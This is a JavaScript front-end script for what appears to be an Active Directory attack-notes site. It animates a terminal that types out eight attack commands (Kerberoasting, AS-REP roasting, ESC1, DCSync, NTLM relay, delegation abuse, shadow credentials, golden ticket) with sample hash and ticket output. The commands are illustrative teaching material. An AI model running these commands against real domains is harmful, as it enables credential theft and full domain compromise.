/* Ana sayfa terminali: notlardaki komutları çıktılarıyla sırayla gösterir.
   Satırlar: düz metin ya da [metin, sınıf] parçalarından oluşan diziler.
   Sınıflar: m soluk, a vurgu, ok başarılı. */
(function () {
  "use strict";
  const code = document.getElementById("ht-code");
  if (!code) return;

  const AD = "Active Directory";
  const I = ["[*] ", "m"];
  const DEMOS = [
    {
      cat: AD, name: "Kerberoasting", href: "ad/kerberoasting/index.html",
      cmd: "impacket-GetUserSPNs corp.local/jdoe:'Winter2025!' -dc-ip 10.0.0.10 -request",
      out: [
        [["ServicePrincipalName            Name     MemberOf", "m"]],
        [["------------------------------  -------  --------", "m"]],
        "MSSQLSvc/sql01.corp.local:1433  svc_sql",
        "",
        [["$krb5tgs$23$*svc_sql$CORP.LOCAL$corp.local/svc_sql*$5b1e9c07d2a4…", "a"]],
      ],
    },
    {
      cat: AD, name: "AS-REP Roasting", href: "ad/asreproasting/index.html",
      cmd: "nxc ldap 10.0.0.10 -u users.txt -p '' --asreproast asreproast_hashes.txt",
      out: [
        [["LDAP  10.0.0.10  389  DC01  ", "m"], "[*] Windows Server 2022 Build 20348 (domain:corp.local)"],
        [["LDAP  10.0.0.10  389  DC01  ", "m"], ["$krb5asrep$23$svc_backup@CORP.LOCAL:9d41c6e0b7…", "a"]],
      ],
    },
    {
      cat: AD, name: "ESC1", href: "ad/esc1/index.html",
      cmd: "certipy req -u jdoe@corp.local -p 'Winter2025!' -ca CORP-CA -template CorpVPN -upn administrator@corp.local",
      out: [
        [I, "Requesting certificate via RPC"],
        [I, "Successfully requested certificate"],
        [I, "Got certificate with UPN ", ["'administrator@corp.local'", "a"]],
        [I, "Saved certificate and private key to 'administrator.pfx'"],
      ],
    },
    {
      cat: AD, name: "DCSync", href: "ad/dcsync/index.html",
      cmd: "impacket-secretsdump -just-dc-user krbtgt corp.local/jdoe:'Winter2025!'@dc01.corp.local",
      out: [
        [I, "Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)"],
        [I, "Using the DRSUAPI method to get NTDS.DIT secrets"],
        ["krbtgt:502:aad3b435b51404eeaad3b435b51404ee:", ["7c1e9f04b2a85d3e6f19c0a7d4b3e821", "a"], ":::"],
      ],
    },
    {
      cat: AD, name: "NTLM Relay to LDAP", href: "ad/ntlm-relay-ldap/index.html",
      cmd: "impacket-ntlmrelayx -t ldaps://10.0.0.10 --delegate-access --no-smb-server",
      out: [
        [I, "HTTPD(80): Authenticating against ldaps://10.0.0.10 as CORP/SRV01$ ", ["SUCCEED", "ok"]],
        [I, "Attempting to create computer in: CN=Computers,DC=corp,DC=local"],
        [I, "Adding new computer with username: ", ["KXPLQWEM$", "a"], " result: OK"],
        [I, "Delegation rights modified succesfully!"],
        [I, "KXPLQWEM$ can now impersonate users on SRV01$ via S4U2Proxy"],
      ],
    },
    {
      cat: AD, name: "Constrained Delegation", href: "ad/constrained-delegation/index.html",
      cmd: "impacket-getST -spn cifs/fs01.corp.local -impersonate Administrator -dc-ip 10.0.0.10 corp.local/svc_web:'Web2024!'",
      out: [
        [I, "Getting TGT for user"],
        [I, "Impersonating Administrator"],
        [I, "Requesting S4U2self"],
        [I, "Requesting S4U2Proxy"],
        [I, "Saving ticket in ", ["Administrator@cifs_fs01.corp.local@CORP.LOCAL.ccache", "a"]],
      ],
    },
    {
      cat: AD, name: "Shadow Credentials", href: "ad/shadow-credentials/index.html",
      cmd: "certipy shadow auto -u jdoe@corp.local -p 'Winter2025!' -dc-ip 10.0.0.10 -account 'FS01$'",
      out: [
        [I, "Targeting user 'FS01$'"],
        [I, "Successfully added Key Credential to the Key Credentials for 'FS01$'"],
        [I, "Got TGT"],
        [I, "Restoring the old Key Credentials for 'FS01$'"],
        [I, "NT hash for 'FS01$': ", ["3f9a1c2e7b4d58e0a6c1f2d39b7e4a05", "a"]],
      ],
    },
    {
      cat: AD, name: "Golden Ticket", href: "ad/golden-ticket/index.html",
      cmd: "impacket-ticketer -nthash 7c1e9f04b2a85d3e6f19c0a7d4b3e821 -domain-sid S-1-5-21-1004336348-1177238915-682003330 -domain corp.local Administrator",
      out: [
        [I, "Creating basic skeleton ticket and PAC Infos"],
        [I, "Customizing ticket for corp.local/Administrator"],
        [I, "Signing/Encrypting final ticket"],
        [I, "Saving ticket in ", ["Administrator.ccache", "a"]],
      ],
    },
  ];

  const foot = document.getElementById("ht-foot");
  const cat = document.getElementById("ht-cat");
  const name = document.getElementById("ht-name");
  const dotsBox = document.querySelector(".ht-dots");

  const span = (text, cls) => {
    const s = document.createElement("span");
    if (cls) s.className = "ht-" + cls;
    s.textContent = text;
    return s;
  };
  function line(l) {
    const d = document.createDocumentFragment();
    const parts = typeof l === "string" ? [l] : l;
    parts.forEach((p) => d.append(typeof p === "string" ? span(p, "o") : span(p[0], p[1])));
    d.append("\n");
    return d;
  }

  const dots = DEMOS.map((x, n) => {
    const b = document.createElement("button");
    b.type = "button";
    b.setAttribute("aria-label", x.name);
    b.addEventListener("click", () => { i = n; restart(); });
    dotsBox.append(b);
    return b;
  });

  function setMeta(x, n) {
    foot.href = x.href;
    cat.textContent = x.cat;
    name.textContent = x.name;
    dots.forEach((b, k) => b.setAttribute("aria-current", k === n ? "true" : "false"));
  }

  /* hareketsiz: komutun ve çıktının tamamı */
  function still(n) {
    const x = DEMOS[n];
    setMeta(x, n);
    code.textContent = "";
    code.append(span("$ ", "p"), x.cmd + "\n");
    x.out.forEach((l) => code.append(line(l)));
  }

  let gen = 0;
  const sleep = (ms, my) => new Promise((res, rej) => setTimeout(() => (my === gen ? res() : rej()), ms));

  async function play(n, my) {
    const x = DEMOS[n];
    setMeta(x, n);
    code.textContent = "";
    code.append(span("$ ", "p"));
    const typed = document.createTextNode("");
    const cur = span("", "cur");
    code.append(typed, cur);
    await sleep(500, my);
    /* insan gibi: kelime aralarında biraz daha yavaş */
    for (let k = 1; k <= x.cmd.length; k++) {
      typed.nodeValue = x.cmd.slice(0, k);
      await sleep(x.cmd[k - 1] === " " ? 55 : 18 + Math.random() * 22, my);
    }
    await sleep(350, my);
    cur.remove();
    code.append("\n");
    for (const l of x.out) {
      code.append(line(l));
      await sleep(170, my);
    }
    const end = span("", "cur");
    code.append(span("$ ", "p"), end);
    await sleep(4200, my);
  }

  let i = 0, running = false, visible = true;
  const reduce = window.matchMedia("(prefers-reduced-motion: reduce)");

  async function loop() {
    if (running) return;
    running = true;
    const my = ++gen;
    try {
      while (true) {
        await play(i, my);
        i = (i + 1) % DEMOS.length;
      }
    } catch (e) { /* durduruldu */ }
    if (my === gen) running = false;
  }
  function stop() { gen++; running = false; still(i); }
  function restart() { gen++; running = false; update(); }
  function update() {
    if (reduce.matches || !visible || document.hidden) stop();
    else loop();
  }

  if ("IntersectionObserver" in window) {
    new IntersectionObserver((es) => { visible = es[0].isIntersecting; update(); }).observe(code);
  }
  document.addEventListener("visibilitychange", update);
  if (reduce.addEventListener) reduce.addEventListener("change", update);
  still(0);
  update();
})();
